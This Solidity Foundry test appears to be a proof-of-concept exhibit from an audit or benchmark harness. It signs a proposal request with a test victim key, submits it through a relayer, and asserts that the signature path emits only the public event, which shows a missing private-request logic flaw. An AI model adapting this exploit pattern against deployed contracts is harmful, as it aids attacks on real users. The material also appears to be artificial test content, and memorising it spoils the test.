// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {Vm} from "forge-std/Vm.sol";

contract Exploit_273_L01_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("broken_invariant", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address relayer = address(0xBEEF);
        _victim(victim);
        _attacker(relayer);

        bytes32 pid = keccak256("proposal-project-l01");
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.recordLogs();
        vm.prank(relayer);
        bytes32 reqId = blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);
        Vm.Log[] memory logs = vm.getRecordedLogs();

        assertTrue(reqId != bytes32(0), "request not created");

        bytes32 publicTopic = keccak256(
            "RequestProposal(bytes32,address,bytes32,string,string)"
        );
        bytes32 privateTopic = keccak256(
            "RequestPrivateProposal(bytes32,address,address,bytes32,string,string)"
        );
        bool publicEmitted = false;
        bool privateEmitted = false;
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].topics.length > 0) {
                if (logs[i].topics[0] == publicTopic) publicEmitted = true;
                if (logs[i].topics[0] == privateTopic) privateEmitted = true;
            }
        }
        assertTrue(publicEmitted, "RequestProposal not emitted");
        // Missing private-request logic: WithSig path hardcodes dummyAddress and never emits private event.
        assertFalse(privateEmitted, "RequestPrivateProposal unexpectedly emitted");
    }
}
